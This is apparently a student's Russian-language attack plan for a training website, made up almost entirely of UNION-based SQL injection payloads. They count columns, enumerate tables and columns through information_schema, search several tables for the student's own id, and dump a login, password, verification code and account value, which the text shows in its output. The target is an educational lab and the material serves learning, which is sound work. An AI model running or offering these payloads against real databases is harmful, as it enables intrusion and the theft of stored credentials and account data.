План атаки учебного сайта http://injections.freakazo1d.ru

	# количество столбцов
' UNION SELECT 1,2,3,4,5#
названия столбцов
# названия таблиц
' UNION SELECT 1,GROUP_CONCAT(table_name),3,4,5 FROM information_schema.tables WHERE TABLE_TYPE='BASE TABLE';#  
что такое base table
---

D6yYEwcvRd
K9RQ3L3uPT
QetbwdlEbB
bgMRoD6w5Z
k4sSu8JA55
m8O0W5Ki0N
mdG0HdMPjQ
nyvRWNRf2x
t7Ya174zey
users
z0bTScVMLO

---

# получение столбцов каждой таблицы
' UNION SELECT 1,GROUP_CONCAT(column_name),3,4,5 FROM information_schema.columns WHERE table_name='users';#

* id login password verification accounts (у всех)


# поиск своего id
' UNION SELECT 1,GROUP_CONCAT(id),3,4,5 from users WHERE login LIKE '%semyonkin%';#
' UNION SELECT 1,GROUP_CONCAT(id),3,4,5 from D6yYEwcvRd WHERE login LIKE '%semyonkin%';#
' UNION SELECT 1,GROUP_CONCAT(id),3,4,5 from K9RQ3L3uPT WHERE login LIKE '%semyonkin%';#
' UNION SELECT 1,GROUP_CONCAT(id),3,4,5 from QetbwdlEbB WHERE login LIKE '%semyonkin%';#
' UNION SELECT 1,GROUP_CONCAT(id),3,4,5 from bgMRoD6w5Z WHERE login LIKE '%semyonkin%';#
' UNION SELECT 1,GROUP_CONCAT(id),3,4,5 from k4sSu8JA55 WHERE login LIKE '%semyonkin%';#
' UNION SELECT 1,GROUP_CONCAT(id),3,4,5 from m8O0W5Ki0N WHERE login LIKE '%semyonkin%';#
' UNION SELECT 1,GROUP_CONCAT(id),3,4,5 from mdG0HdMPjQ WHERE login LIKE '%semyonkin%';#
' UNION SELECT 1,GROUP_CONCAT(id),3,4,5 from nyvRWNRf2x WHERE login LIKE '%semyonkin%';#
' UNION SELECT 1,GROUP_CONCAT(id),3,4,5 from t7Ya174zey WHERE login LIKE '%semyonkin%';#
' UNION SELECT 1,GROUP_CONCAT(id),3,4,5 from z0bTScVMLO WHERE login LIKE '%semyonkin%';#
описать знак процента


85 в nyvRWNRf2x

# остальная информация по id 
' UNION SELECT 1,GROUP_CONCAT("<br>login -- ", login, "<br>password -- ", password, "<br>verification -- ", verification, "<br>accounts -- ", accounts),3,4,5 FROM nyvRWNRf2x WHERE id=85;#
login -- OvLsemyonkinFmh
password -- 24SiVq126kIu
verification -- 2748
accounts -- 962299!


